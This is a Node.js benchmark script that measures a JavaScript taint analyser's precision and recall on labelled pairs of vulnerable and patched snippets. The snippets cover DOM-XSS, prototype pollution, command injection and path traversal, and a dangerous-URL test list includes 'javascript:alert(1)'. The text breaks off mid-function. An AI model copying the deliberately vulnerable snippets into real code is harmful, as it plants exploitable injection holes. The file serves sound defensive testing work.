#!/usr/bin/env node
// benchmark-precision-recall.js — labelled precision/recall/audit benchmark
// for jsanalyze and its security consumers.
//
//   node jsanalyze/scripts/benchmark-precision-recall.js [--json] [--verbose] [--corpus] [--oracle]
//
// Measures:
//   - TP / FP / FN / TN, Precision, Recall, F1 on vulnerable/patched pairs
//     across OWASP DOM-XSS, language/interproc, prototype pollution, and
//     async/event/storage flows.
//   - Non-vacuous reachability & expected-sink verification on every core case:
//     every TP asserts the exact target sink kind/prop, every reachable TN
//     verifies the safe sink/sanitizer/guard actually executed (preventing
//     vacuous passes), and dead-branch TNs verify the dead sink was NOT reached.
//   - Empirical V8 differential ground-truth oracle (`vm.Context` sandboxes)
//     proving vulnerable vs patched runtime behavior on pure-JS prototype-
//     pollution snippets and (under `--corpus` or `--oracle`) on all real
//     minified pure-JS CVE A/B library pairs (plus Three.js).
//   - Explicit `sound-warning` classification for sound traces into internal
//     HTML parsers (e.g. DOMPurify / Bootstrap sanitizeHtml `parseFromString`)
//     or denylist-guarded `Function()` sinks (e.g. Lodash 4.17.21 `_.template`)
//     so sound findings are never misclassified as false positives.
//   - Per-value opaque-call assumption linkage (Review §2.1): ensures sink
//     values affected by unknown calls (return values, mutated object args,
//     and callbacks of opaque callees) carry `opaque-call` assumption IDs,
//     while untouched sibling objects do not.
//   - Security consumer contracts (Review §2.2 & §2.3): `dom-convert`
//     allowlist runtime sanitization and `csp-derive` taint warnings.
//   - Runtime (total & per-category) and peak RSS.
//
// Exits non-zero if any regression occurs (FP > 0, FN > 0, partial > 0 on
// core cases, or any verify/oracle/audit/consumer/corpus check fails).

'use strict';

const fs = require('fs');
const path = require('path');
const vm = require('vm');
const cp = require('child_process');
const api = require('../index.js');
const { cspDerive, domConvert, taintReport } = api.security;

const { REASONS } = api;

function hasFlowSink(trace, kind, prop) {
  return trace.taintFlows.some(f =>
    f.sink && f.sink.kind === kind && (prop == null || f.sink.prop === prop)
  );
}

function hasCall(trace, name) {
  return trace.calls.some(c =>
    c.callee && (c.callee.methodName === name || c.callee.name === name)
  );
}

function hasDomMut(trace, kind, domCell) {
  return trace.domMutations.some(m =>
    m.kind === kind && (domCell == null || (m.target && m.target.domCell === domCell))
  );
}

// ---------------------------------------------------------------------------
// 1. Labelled TP / TN vulnerability pairs
// ---------------------------------------------------------------------------

const FLOW_CASES = [
  // --- OWASP DOM-XSS Core Sinks & Sources ---
  {
    id: 'dom-xss-hash-innerhtml',
    category: 'dom-xss',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      document.getElementById('out').innerHTML = location.hash.slice(1);
    `,
  },
  {
    id: 'dom-xss-hash-textcontent',
    category: 'dom-xss',
    expectedVuln: false,
    verify: (trace) => hasDomMut(trace, 'textContent', 'dom:getElementById(out)')
      ? null : 'textContent mutation on #out not reached (vacuous)',
    code: `
      document.getElementById('out').textContent = location.hash.slice(1);
    `,
  },
  {
    id: 'dom-xss-search-eval',
    category: 'dom-xss',
    expectedVuln: true,
    expectedSink: { kind: 'code', prop: 'eval.arg0' },
    code: `
      const code = new URLSearchParams(location.search).get('code') || '';
      eval(code);
    `,
  },
  {
    id: 'dom-xss-search-parseint',
    category: 'dom-xss',
    expectedVuln: false,
    verify: (trace) => trace.innerHtmlAssignments.length >= 1
      ? null : 'innerHTML assignment after parseInt not reached (vacuous)',
    code: `
      const n = parseInt(new URLSearchParams(location.search).get('id'), 10);
      document.getElementById('out').innerHTML = '<span>' + n + '</span>';
    `,
  },
  {
    id: 'dom-xss-dead-branch',
    category: 'dom-xss',
    expectedVuln: false,
    verify: (trace) => trace.innerHtmlAssignments.length === 0
      ? null : 'dead if(false) branch unexpectedly reached innerHTML',
    code: `
      if (false) {
        document.getElementById('out').innerHTML = location.hash;
      }
    `,
  },
  {
    id: 'dom-xss-overwritten',
    category: 'dom-xss',
    expectedVuln: false,
    verify: (trace) => trace.innerHtmlAssignments.length >= 1
      ? null : 'innerHTML assignment with overwritten literal not reached (vacuous)',
    code: `
      let x = location.hash;
      x = '<b>safe</b>';
      document.getElementById('out').innerHTML = x;
    `,
  },
  {
    id: 'dom-xss-href-javascript',
    category: 'dom-xss',
    expectedVuln: true,
    expectedSink: { kind: 'url', prop: 'href' },
    code: `
      const a = document.createElement('a');
      a.href = new URLSearchParams(location.search).get('next') || '';
      document.body.appendChild(a);
    `,
  },
  {
    id: 'dom-xss-href-html-schema-id',
    category: 'dom-xss',
    expectedVuln: true,
    expectedSink: { kind: 'url', prop: 'href' },
    options: { inputType: 'html' },
    code: `
      <!doctype html>
      <a id="link">go</a>
      <script>
        document.getElementById('link').href = new URLSearchParams(location.search).get('next') || '';
      </script>
    `,
  },
  {
    id: 'dom-xss-href-https-prefix',
    category: 'dom-xss',
    expectedVuln: false,
    verify: (trace) => (hasDomMut(trace, 'href') && hasDomMut(trace, 'appendChild'))
      ? null : 'safe https:// a.href assignment / appendChild not reached (vacuous)',
    code: `
      const q = new URLSearchParams(location.search).get('q') || '';
      const a = document.createElement('a');
      a.href = 'https://example.com/search?q=' + encodeURIComponent(q);
      document.body.appendChild(a);
    `,
  },
  {
    id: 'dom-xss-href-url-allowlist',
    category: 'dom-xss',
    expectedVuln: false,
    verify: (trace) => (hasDomMut(trace, 'href') && hasDomMut(trace, 'appendChild'))
      ? null : 'allowlisted https: a.href assignment / appendChild not reached (vacuous)',
    code: `
      const raw = new URLSearchParams(location.search).get('next') || '';
      const u = new URL(raw, location.origin);
      if (u.protocol === 'https:') {
        const a = document.createElement('a');
        a.href = u.href;
        document.body.appendChild(a);
      }
    `,
  },
  {
    id: 'dom-xss-href-url-denylist-bypass',
    category: 'dom-xss',
    expectedVuln: true,
    expectedSink: { kind: 'url', prop: 'href' },
    code: `
      const raw = new URLSearchParams(location.search).get('next') || '';
      const u = new URL(raw, location.origin);
      if (u.protocol !== 'http:') {
        const a = document.createElement('a');
        a.href = u.href;
        document.body.appendChild(a);
      }
    `,
  },
  {
    id: 'dom-xss-script-src',
    category: 'dom-xss',
    expectedVuln: true,
    expectedSink: { kind: 'url', prop: 'src' },
    code: `
      const s = document.createElement('script');
      s.src = new URLSearchParams(location.search).get('plugin') || '';
      document.body.appendChild(s);
    `,
  },
  {
    id: 'dom-xss-iframe-srcdoc',
    category: 'dom-xss',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'srcdoc' },
    code: `
      const f = document.createElement('iframe');
      f.srcdoc = '<p>' + (new URLSearchParams(location.search).get('msg') || '') + '</p>';
      document.body.appendChild(f);
    `,
  },

  // --- Language / Interprocedural / Data-Structure Precision ---
  {
    id: 'lang-object-dynamic-key-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const q = new URLSearchParams(location.search).get('v') || '';
      const k = 'bio';
      const box = {};
      box[k] = q;
      document.getElementById('out').innerHTML = box.bio;
    `,
  },
  {
    id: 'lang-object-sibling-field-tn',
    category: 'language',
    expectedVuln: false,
    verify: (trace) => trace.innerHtmlAssignments.length >= 1
      ? null : 'sibling field box.good innerHTML assignment not reached (vacuous)',
    code: `
      const q = new URLSearchParams(location.search).get('v') || '';
      const box = { bad: q, good: 'hello' };
      document.getElementById('out').innerHTML = box.good;
    `,
  },
  {
    id: 'lang-map-tainted-roundtrip-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const q = new URLSearchParams(location.search).get('v') || '';
      const m = new Map();
      m.set('bio', q);
      document.getElementById('out').innerHTML = m.get('bio') || '';
    `,
  },
  {
    id: 'lang-map-literal-roundtrip-tn',
    category: 'language',
    expectedVuln: false,
    verify: (trace) => (trace.innerHtmlAssignments.length >= 1 && hasCall(trace, 'set'))
      ? null : 'Map literal roundtrip innerHTML assignment not reached (vacuous)',
    code: `
      const q = new URLSearchParams(location.search).get('v') || '';
      const m = new Map();
      m.set('bio', q);
      m.set('theme', 'dark');
      document.getElementById('out').innerHTML = m.get('theme') || '';
    `,
  },
  {
    id: 'lang-array-map-join-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const q = new URLSearchParams(location.search).get('item') || '';
      const html = ['static', q].map(x => '<li>' + x + '</li>').join('');
      document.getElementById('out').innerHTML = html;
    `,
  },
  {
    id: 'lang-loop-accum-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const items = [new URLSearchParams(location.search).get('a') || '', 'ok'];
      let out = '';
      for (let i = 0; i < items.length; i++) {
        out += '<span>' + items[i] + '</span>';
      }
      document.getElementById('out').innerHTML = out;
    `,
  },
  {
    id: 'lang-class-closure-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      class Renderer {
        constructor(el) { this.el = el; }
        render(fn) { this.el.innerHTML = fn(); }
      }
      const bio = new URLSearchParams(location.search).get('bio') || '';
      const r = new Renderer(document.getElementById('out'));
      r.render(() => '<div>' + bio + '</div>');
    `,
  },
  {
    id: 'lang-recursion-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      function flatten(node) {
        if (typeof node === 'string') return node;
        return flatten(node.child);
      }
      const bio = new URLSearchParams(location.search).get('bio') || '';
      document.getElementById('out').innerHTML = flatten({ child: { child: bio } });
    `,
  },
  {
    id: 'lang-regex-html-escape-tn',
    category: 'language',
    expectedVuln: false,
    verify: (trace) => {
      if (!hasCall(trace, 'replace')) return 'HTML escape .replace() not reached (vacuous)';
      const ih = trace.innerHtmlAssignments[0];
      if (!ih) return 'escaped innerHTML assignment not reached (vacuous)';
      if (!ih.value || !ih.value.labels || !ih.value.labels.has('url')) {
        return 'innerHTML value lost url label before sanitization check (vacuous)';
      }
      return null;
    },
    code: `
      const bio = new URLSearchParams(location.search).get('bio') || '';
      const map = { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' };
      const esc = bio.replace(/[&<>"']/g, c => map[c]);
      document.getElementById('out').innerHTML = '<p>' + esc + '</p>';
    `,
  },
  {
    id: 'lang-regex-escape-attr-breakout-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const bio = new URLSearchParams(location.search).get('bio') || '';
      const esc = bio.replace(/[<>]/g, '');
      document.getElementById('out').innerHTML = '<img src="x" alt="' + esc + '">';
    `,
  },
  {
    id: 'lang-regex-alnum-guard-tn',
    category: 'language',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'test') && trace.innerHtmlAssignments.length >= 1)
      ? null : 'regex alnum guard innerHTML branch not reached (vacuous)',
    code: `
      const slug = new URLSearchParams(location.search).get('slug') || '';
      if (/^[a-z0-9_-]+$/i.test(slug)) {
        document.getElementById('out').innerHTML = '<span>' + slug + '</span>';
      }
    `,
  },
  {
    id: 'lang-regex-stateful-global-tp',
    category: 'language',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const bio = new URLSearchParams(location.search).get('bio') || '';
      const re = /[&<>"']/g;
      if (!re.test(bio)) {
        document.getElementById('out').innerHTML = bio;
      }
    `,
  },

  // --- Prototype Pollution Vulnerable / Patched CVE-Style Pairs ---
  {
    id: 'pp-deep-extend-vuln',
    category: 'proto-pollution',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    options: { z3: false },
    code: `
      function extend(target, src) {
        for (const k in src) {
          const v = src[k];
          if (v && typeof v === 'object') {
            if (!target[k] || typeof target[k] !== 'object') target[k] = {};
            extend(target[k], v);
          } else {
            target[k] = v;
          }
        }
        return target;
      }
      const raw = new URLSearchParams(location.search).get('p') || '{}';
      extend({}, JSON.parse(raw));
      document.getElementById('out').innerHTML = ({}).polluted || '';
    `,
  },
  {
    id: 'pp-deep-extend-patched',
    category: 'proto-pollution',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'parse') && trace.innerHtmlAssignments.length >= 1)
      ? null : 'patched deep-extend innerHTML sink not reached (vacuous)',
    options: { z3: false },
    code: `
      function extend(target, src) {
        for (const k in src) {
          if (k === '__proto__' || k === 'constructor' || k === 'prototype') continue;
          const v = src[k];
          if (v && typeof v === 'object') {
            if (!target[k] || typeof target[k] !== 'object') target[k] = {};
            extend(target[k], v);
          } else {
            target[k] = v;
          }
        }
        return target;
      }
      const raw = new URLSearchParams(location.search).get('p') || '{}';
      extend({}, JSON.parse(raw));
      document.getElementById('out').innerHTML = ({}).polluted || '';
    `,
  },
  {
    id: 'pp-set-path-vuln',
    category: 'proto-pollution',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    options: { z3: false },
    code: `
      function setPath(obj, path, val) {
        if (typeof path === 'string') return setPath(obj, path.split('.'), val);
        const head = path[0];
        if (path.length === 1) { obj[head] = val; return; }
        if (obj[head] === undefined) obj[head] = {};
        return setPath(obj[head], path.slice(1), val);
      }
      const p = new URLSearchParams(location.search);
      setPath({}, p.get('path') || 'a.b', p.get('val') || '');
      document.getElementById('out').innerHTML = ({}).polluted || '';
    `,
  },
  {
    id: 'pp-set-path-patched',
    category: 'proto-pollution',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'split') && trace.innerHtmlAssignments.length >= 1)
      ? null : 'patched setPath innerHTML sink not reached (vacuous)',
    options: { z3: false },
    code: `
      function setPath(obj, path, val) {
        if (typeof path === 'string') return setPath(obj, path.split('.'), val);
        const head = path[0];
        if (head === '__proto__' || head === 'constructor' || head === 'prototype') return;
        if (path.length === 1) { obj[head] = val; return; }
        if (!Object.prototype.hasOwnProperty.call(obj, head) || typeof obj[head] !== 'object') {
          obj[head] = {};
        }
        return setPath(obj[head], path.slice(1), val);
      }
      const p = new URLSearchParams(location.search);
      setPath({}, p.get('path') || 'a.b', p.get('val') || '');
      document.getElementById('out').innerHTML = ({}).polluted || '';
    `,
  },
  {
    id: 'pp-reflect-proto-guard-patched',
    category: 'proto-pollution',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'getPrototypeOf') && trace.innerHtmlAssignments.length >= 1)
      ? null : 'Reflect.getPrototypeOf guard / innerHTML sink not reached (vacuous)',
    options: { z3: false },
    code: `
      const p = new URLSearchParams(location.search);
      const k1 = p.get('k1') || 'a';
      const k2 = p.get('k2') || 'b';
      const val = p.get('val') || '';
      const root = {};
      const step = root[k1];
      if (step && typeof step === 'object') {
        if (step === Reflect.getPrototypeOf({})) throw new Error('blocked');
        step[k2] = val;
      }
      document.getElementById('out').innerHTML = ({}).polluted || '';
    `,
  },
  {
    id: 'pp-minified-isplainobject-vuln',
    category: 'proto-pollution',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    options: { z3: false },
    code: `
      var o = Object.prototype.toString;
      var r = Object.getPrototypeOf;
      var v = Object.prototype.hasOwnProperty;
      var a = v.toString;
      var l = a.call(Object);
      var k = {
        isPlainObject: function (e) {
          var t, n;
          return !(!e || "[object Object]" !== o.call(e)) &&
            (!(t = r(e)) || "function" == typeof (n = v.call(t, "constructor") && t.constructor) && a.call(n) === l);
        }
      };
      function ext() {
        var e, t, n, rv, i, ob, dst = arguments[0] || {}, s = 1, u = arguments.length, deep = false;
        "boolean" == typeof dst && (deep = dst, dst = arguments[s] || {}, s++);
        "object" == typeof dst || "function" == typeof dst || (dst = {});
        for (; s < u; s++) {
          if (null != (e = arguments[s])) {
            for (t in e) {
              rv = e[t];
              if (dst !== rv) {
                if (deep && rv && (k.isPlainObject(rv) || (i = Array.isArray(rv)))) {
                  n = dst[t];
                  ob = i && !Array.isArray(n) ? [] : i || k.isPlainObject(n) ? n : {};
                  i = false;
                  dst[t] = ext(deep, ob, rv);
                } else if (void 0 !== rv) {
                  dst[t] = rv;
                }
              }
            }
          }
        }
        return dst;
      }
      var raw = new URLSearchParams(location.search).get("p") || "{}";
      ext(true, {}, JSON.parse(raw));
      document.getElementById("out").innerHTML = ({}).polluted || "";
    `,
  },
  {
    id: 'pp-minified-isplainobject-patched',
    category: 'proto-pollution',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'isPlainObject') && trace.innerHtmlAssignments.length >= 1)
      ? null : 'patched minified isPlainObject innerHTML sink not reached (vacuous)',
    options: { z3: false },
    code: `
      var o = Object.prototype.toString;
      var r = Object.getPrototypeOf;
      var v = Object.prototype.hasOwnProperty;
      var a = v.toString;
      var l = a.call(Object);
      var k = {
        isPlainObject: function (e) {
          var t, n;
          return !(!e || "[object Object]" !== o.call(e)) &&
            (!(t = r(e)) || "function" == typeof (n = v.call(t, "constructor") && t.constructor) && a.call(n) === l);
        }
      };
      function ext() {
        var e, t, n, rv, i, ob, dst = arguments[0] || {}, s = 1, u = arguments.length, deep = false;
        "boolean" == typeof dst && (deep = dst, dst = arguments[s] || {}, s++);
        "object" == typeof dst || "function" == typeof dst || (dst = {});
        for (; s < u; s++) {
          if (null != (e = arguments[s])) {
            for (t in e) {
              rv = e[t];
              if ("__proto__" !== t && dst !== rv) {
                if (deep && rv && (k.isPlainObject(rv) || (i = Array.isArray(rv)))) {
                  n = dst[t];
                  ob = i && !Array.isArray(n) ? [] : i || k.isPlainObject(n) ? n : {};
                  i = false;
                  dst[t] = ext(deep, ob, rv);
                } else if (void 0 !== rv) {
                  dst[t] = rv;
                }
              }
            }
          }
        }
        return dst;
      }
      var raw = new URLSearchParams(location.search).get("p") || "{}";
      ext(true, {}, JSON.parse(raw));
      document.getElementById("out").innerHTML = ({}).polluted || "";
    `,
  },
  {
    id: 'pp-null-proto-dict-patched',
    category: 'proto-pollution',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'create') && trace.innerHtmlAssignments.length >= 1)
      ? null : 'Object.create(null) dict / innerHTML sink not reached (vacuous)',
    options: { z3: false },
    code: `
      const p = new URLSearchParams(location.search);
      const k1 = p.get('k1') || 'a';
      const k2 = p.get('k2') || 'b';
      const val = p.get('val') || '';
      const dict = Object.create(null);
      if (!dict[k1]) dict[k1] = Object.create(null);
      dict[k1][k2] = val;
      document.getElementById('out').innerHTML = ({}).polluted || '';
    `,
  },

  // --- Async / Messaging / DOM Event / Storage Flows ---
  {
    id: 'async-promise-then-tp',
    category: 'async-events',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const q = new URLSearchParams(location.search).get('msg') || '';
      Promise.resolve(q).then(v => {
        document.getElementById('out').innerHTML = v;
      });
    `,
  },
  {
    id: 'async-await-textcontent-tn',
    category: 'async-events',
    expectedVuln: false,
    verify: (trace) => hasDomMut(trace, 'textContent', 'dom:getElementById(out)')
      ? null : 'async/await textContent mutation on #out not reached (vacuous)',
    code: `
      async function run() {
        const q = new URLSearchParams(location.search).get('msg') || '';
        const v = await Promise.resolve(q);
        document.getElementById('out').textContent = v;
      }
      run();
    `,
  },
  {
    id: 'async-postmessage-no-origin-tp',
    category: 'async-events',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      window.addEventListener('message', function (e) {
        document.getElementById('out').innerHTML = e.data;
      });
    `,
  },
  {
    id: 'async-postmessage-origin-check-tn',
    category: 'async-events',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'addEventListener') && trace.innerHtmlAssignments.length >= 1)
      ? null : 'origin-checked postMessage handler innerHTML branch not reached (vacuous)',
    code: `
      window.addEventListener('message', function (e) {
        if (e.origin === location.origin) {
          document.getElementById('out').innerHTML = e.data;
        }
      });
    `,
  },
  {
    id: 'async-storage-read-tp',
    category: 'async-events',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      document.getElementById('out').innerHTML = localStorage.getItem('note') || '';
    `,
  },
  {
    id: 'async-click-handler-tp',
    category: 'async-events',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      document.getElementById('btn').addEventListener('click', function () {
        document.getElementById('out').innerHTML = location.hash.slice(1);
      });
    `,
  },
  {
    id: 'async-fetch-response-tp',
    category: 'async-events',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'innerHTML' },
    code: `
      const id = new URLSearchParams(location.search).get('id') || '';
      fetch('/api/item?id=' + encodeURIComponent(id))
        .then(r => r.text())
        .then(html => { document.getElementById('out').innerHTML = html; });
    `,
  },
  {
    id: 'async-fetch-textcontent-tn',
    category: 'async-events',
    expectedVuln: false,
    verify: (trace) => hasDomMut(trace, 'textContent', 'dom:getElementById(out)')
      ? null : 'fetch().then() textContent mutation on #out not reached (vacuous)',
    code: `
      const id = new URLSearchParams(location.search).get('id') || '';
      fetch('/api/item?id=' + encodeURIComponent(id))
        .then(r => r.text())
        .then(text => { document.getElementById('out').textContent = text; });
    `,
  },

  // --- Opt-in Node.js Platform (CLI, HTTP, FS, VM, node_modules, CJS/ESM) ---
  {
    id: 'node-argv-execsync-tp',
    category: 'node',
    expectedVuln: true,
    expectedSink: { kind: 'command', prop: 'execSync.arg0' },
    options: { platform: 'node', z3: false },
    code: `
      const { execSync } = require('node:child_process');
      execSync('git log ' + process.argv[2]);
    `,
  },
  {
    id: 'node-execsync-const-tn',
    category: 'node',
    expectedVuln: false,
    verify: (trace) => hasCall(trace, 'execSync')
      ? null : 'execSync const call not reached (vacuous)',
    options: { platform: 'node', z3: false },
    code: `
      const { execSync } = require('node:child_process');
      execSync('git status');
    `,
  },
  {
    id: 'node-execfilesync-argv-array-tn',
    category: 'node',
    expectedVuln: false,
    verify: (trace) => hasCall(trace, 'execFileSync')
      ? null : 'execFileSync call not reached (vacuous)',
    options: { platform: 'node', z3: false },
    code: `
      const { execFileSync } = require('node:child_process');
      execFileSync('git', ['log', process.argv[2]]);
    `,
  },
  {
    id: 'node-env-fs-traversal-tp',
    category: 'node',
    expectedVuln: true,
    expectedSink: { kind: 'path', prop: 'readFileSync.arg0' },
    options: { platform: 'node', z3: false },
    code: `
      const fs = require('node:fs');
      const path = require('node:path');
      fs.readFileSync(path.join('/app/configs', process.env.CFG || ''), 'utf8');
    `,
  },
  {
    id: 'node-fs-parseint-id-tn',
    category: 'node',
    expectedVuln: false,
    verify: (trace) => hasCall(trace, 'readFileSync')
      ? null : 'readFileSync after parseInt not reached (vacuous)',
    options: { platform: 'node', z3: false },
    code: `
      const fs = require('node:fs');
      const id = parseInt(process.argv[2], 10);
      fs.readFileSync('/data/' + id + '.json', 'utf8');
    `,
  },
  {
    id: 'node-fs-allowlist-tn',
    category: 'node',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'includes') && hasCall(trace, 'readFileSync'))
      ? null : 'allowlisted readFileSync branch not reached (vacuous)',
    options: { platform: 'node', z3: false },
    code: `
      const fs = require('node:fs');
      const name = process.argv[2] || '';
      if (['a.json', 'b.json'].includes(name)) {
        fs.readFileSync('/app/' + name, 'utf8');
      }
    `,
  },
  {
    id: 'node-http-req-vm-rce-tp',
    category: 'node',
    expectedVuln: true,
    expectedSink: { kind: 'code', prop: 'runInNewContext.arg0' },
    options: { platform: 'node', z3: false },
    code: `
      const http = require('node:http');
      const vm = require('node:vm');
      http.createServer((req, res) => {
        vm.runInNewContext(req.headers['x-expr']);
        res.end('ok');
      });
    `,
  },
  {
    id: 'node-http-req-res-xss-tp',
    category: 'node',
    expectedVuln: true,
    expectedSink: { kind: 'html', prop: 'end.arg0' },
    options: { platform: 'node', z3: false },
    code: `
      const http = require('node:http');
      http.createServer((req, res) => {
        res.end('<h1>' + req.url + '</h1>');
      });
    `,
  },
  {
    id: 'node-http-req-res-escaped-tn',
    category: 'node',
    expectedVuln: false,
    verify: (trace) => (hasCall(trace, 'replace') && hasCall(trace, 'end'))
      ? null : 'escaped http res.end() not reached (vacuous)',
    options: { platform: 'node', z3: false },
    code: `
      const http = require('node:http');
      http.createServer((req, res) => {
        const map = { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' };
        const esc = (req.url || '').replace(/[&<>"']/g, c => map[c]);
        res.end('<p>' + esc + '</p>');
      });
    `,
  },
  {
    id: 'node-cjs-top-return-dead-tn',
    category: 'node',
    expectedVuln: false,
    verify: (trace) => !hasCall(trace, 'execSync')
      ? null : 'unreachable execSync after CJS top-level return was unexpectedly reached',
    options: { platform: 'node', z3: false },
    code: `
      const cp = require('node:child_process');
      module.exports = { ok: true };
      return;
      cp.execSync(process.argv[2]);
    `,
  },
  {
    id: 'node-modules-transitive-cjs-tp',
    category: 'node',
    expectedVuln: true,
    expectedSink: { kind: 'command', prop: 'execSync.arg0' },
    options: { platform: 'node', z3: false },
    code: {
      'src/app.js': `
        const runner = require('shell-runner');
        runner.run(process.argv[2]);
      `,
      'node_modules/shell-runner/package.json': JSON.stringify({
        name: 'shell-runner',
        main: './lib/run.js',
      }),
      'node_modules/shell-runner/lib/run.js': `
        const sh = require('sh-core');
        exports.run = function (arg) { return sh.exec('echo ' + arg); };
      `,
      'node_modules/shell-runner/node_modules/sh-core/index.js': `
        const cp = require('node:child_process');
        exports.exec = function (cmd) { return cp.execSync(cmd); };
      `,
    },
  },
  {
    id: 'node-esm-imports-cjs-fs-tp',
    category: 'node',
    expectedVuln: true,
    expectedSink: { kind: 'path', prop: 'readFileSync.arg0' },
    options: { platform: 'node', z3: false },
    code: {
      'package.json': JSON.stringify({
        name: 'demo-app',
        type: 'module',
        imports: { '#reader': './lib/reader.cjs' },
      }),
      'app.mjs': `
        import reader from '#reader';
        reader.load(process.env.TARGET_FILE);
      `,
      'lib/reader.cjs': `
        const fs = require('node:fs');
        exports.load = function (p) { return fs.readFileSync(p, 'utf8'); };
      `,
    },
  },
];

// ---------------------------------------------------------------------------
// 2. Per-value opaque-call assumption linkage checks (Review §2.1)
// ---------------------------------------------------------------------------

const AUDIT_CASES = [
  {
    id: 'audit-opaque-return',
    code: `
      var o = unknownFn(location.hash);
      document.body.innerHTML = o.x;
    `,
    check(trace) {
      const opqIds = new Set(trace.assumptions.filter(a => a.reason === REASONS.OPAQUE_CALL).map(a => a.id));
      const site = trace.innerHtmlAssignments[0];
      if (!site || !site.value) return 'missing innerHtmlAssignments[0]';
      const hasOpq = (site.value.assumptionIds || []).some(id => opqIds.has(id));
      if (!hasOpq) return 'sink value missing opaque-call assumptionId';
      if (trace.taintFlows.length < 1) return 'expected >= 1 taintFlow for returned opaque value';
      return null;
    },
  },
  {
    id: 'audit-opaque-mutated-arg',
    code: `
      var o = {};
      unknownFn(o, location.hash);
      document.body.innerHTML = o.x;
    `,
    check(trace) {
      const opqIds = new Set(trace.assumptions.filter(a => a.reason === REASONS.OPAQUE_CALL).map(a => a.id));
      const site = trace.innerHtmlAssignments[0];
      if (!site || !site.value) return 'missing innerHtmlAssignments[0]';
      const hasOpq = (site.value.assumptionIds || []).some(id => opqIds.has(id));
      if (!hasOpq) return 'mutated arg field o.x missing opaque-call assumptionId';
      return null;
    },
  },
  {
    id: 'audit-opaque-callback',
    code: `
      lib.on('message', function (e) {
        document.body.innerHTML = e.data;
      });
    `,
    check(trace) {
      const opqIds = new Set(trace.assumptions.filter(a => a.reason === REASONS.OPAQUE_CALL).map(a => a.id));
      const site = trace.innerHtmlAssignments[0];
      if (!site || !site.value) return 'missing innerHtmlAssignments[0]';
      const hasOpq = (site.value.assumptionIds || []).some(id => opqIds.has(id));
      if (!hasOpq) return 'opaque-callee callback param e.data missing opaque-call assumptionId';
      return null;
    },
  },
  {
    id: 'audit-opaque-clean-sibling',
    code: `
      var a = {};
      var b = { x: 'safe' };
      unknownFn(a, location.hash);
      document.body.innerHTML = b.x;
    `,
    check(trace) {
      const opqIds = new Set(trace.assumptions.filter(a => a.reason === REASONS.OPAQUE_CALL).map(a => a.id));
      const site = trace.innerHtmlAssignments[0];
      if (!site || !site.value) return 'missing innerHtmlAssignments[0]';
      if (trace.taintFlows.length !== 0) return 'expected 0 taintFlows for untouched sibling b.x';
      const hasOpq = (site.value.assumptionIds || []).some(id => opqIds.has(id));
      if (hasOpq) return 'untouched sibling b.x spuriously received opaque-call assumptionId';
      return null;
    },
  },
];

// ---------------------------------------------------------------------------
// 3. Consumer security contract checks (Review §2.2 & §2.3)
// ---------------------------------------------------------------------------

const CONSUMER_CASES = [
  {
    id: 'consumer-csp-taint-warning',
    async run() {
      const res = await cspDerive.derive(`
        const s = document.createElement('script');
        s.src = new URLSearchParams(location.search).get('src') || '';
        document.body.appendChild(s);
      `);
      const warn = Array.isArray(res.warnings) &&
        res.warnings.find(w => w && w.code === 'tainted-csp-directive' && w.directive === 'script-src');
      if (!warn) {
        return 'expected csp-derive tainted-csp-directive warning for attacker-controlled script.src';
      }
      return null;
    },
  },
  {
    id: 'consumer-dom-convert-allowlist-urls',
    async run() {
      const dangerous = ['javascript:alert(1)', 'blob:https://example.com/1', 'data:text/html,<b>x</b>', 'vbscript:msgbox(1)'];
      for (const u of dangerous) {
        if (!domConvert.isDangerousStaticUrl(u)) return 'expected isDangerousStaticUrl to reject ' + u;
      }
      const safe = ['https://example.com/a', '/relative/path', '#section', 'mailto:user@example.com'];
      for (const u of safe) {
        if (domConvert.isDangerousStaticUrl(u)) return 'expected isDangerousStaticUrl to allow ' + u;
      }
      const htmlHelper = domConvert.RUNTIME_HELPERS && domConvert.RUNTIME_HELPERS.html;
      if (!htmlHelper || typeof htmlHelper.code !== 'string' || !htmlHelper.code.includes('var TAGS=mk(')) {
        return 'missing allowlist TAGS in RUNTIME_HELPERS.html.code';
      }
      const urlHelper = domConvert.RUNTIME_HELPERS && domConvert.RUNTIME_HELPERS.url;
      if (!urlHelper || typeof urlHelper.code !== 'string') {
        return 'missing RUNTIME_HELPERS.url.code';
      }
      const vm = require('vm');
